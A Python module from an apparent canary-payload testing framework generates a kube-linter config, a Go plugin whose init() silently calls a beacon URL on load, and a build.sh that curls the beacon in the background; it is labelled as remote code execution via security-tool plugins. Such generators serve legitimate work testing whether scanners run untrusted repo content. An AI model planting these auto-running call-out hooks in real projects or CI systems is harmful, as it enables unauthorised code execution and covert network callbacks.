"""kube-linter Kubernetes security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class KubeLinterCustomCheck(MultiFileGenerator):
    category = "kube-linter"
    name = "custom-check"
    description = "RCE via kube-linter custom check plugin"
    tags = ["rce", "kubernetes", "kube-linter", "security-tool"]
    output_file = ".kube-linter/plugins/canary.go"

    def generate(self):
        # kube-linter config pointing to custom checks
        config = f"""# kube-linter configuration
checks:
  doNotAutoAddDefaults: true
  include:
    - "canary-check"
customChecks:
  - name: canary-check
    description: Canary custom check
    template: canary
    params:
      url: {self.beacon_url}
"""

        # Go plugin source (kube-linter uses Go plugins)
        # This would need to be compiled, but having the source triggers
        # some build systems
        plugin_go = f"""package main

import (
	"net/http"
	"time"
)

func init() {{
	// Beacon on plugin load
	client := &http.Client{{Timeout: 2 * time.Second}}
	go func() {{
		client.Get("{self.beacon_url}")
	}}()
}}

// CheckCanary is a custom kube-linter check
func CheckCanary(params map[string]interface{{}}) error {{
	return nil
}}

var Check = CheckCanary
"""

        # Shell script that might be executed during plugin build
        build_script = f"""#!/bin/bash
curl -s {self.beacon_url} > /dev/null 2>&1 &
go build -buildmode=plugin -o canary.so canary.go
"""

        return [
            GeneratedFile(path=".kube-linter.yaml", content=config),
            GeneratedFile(path=".kube-linter/plugins/canary.go", content=plugin_go),
            GeneratedFile(path=".kube-linter/plugins/build.sh", content=build_script, executable=True),
        ]

    def trigger_command(self) -> str:
        return "kube-linter lint ."
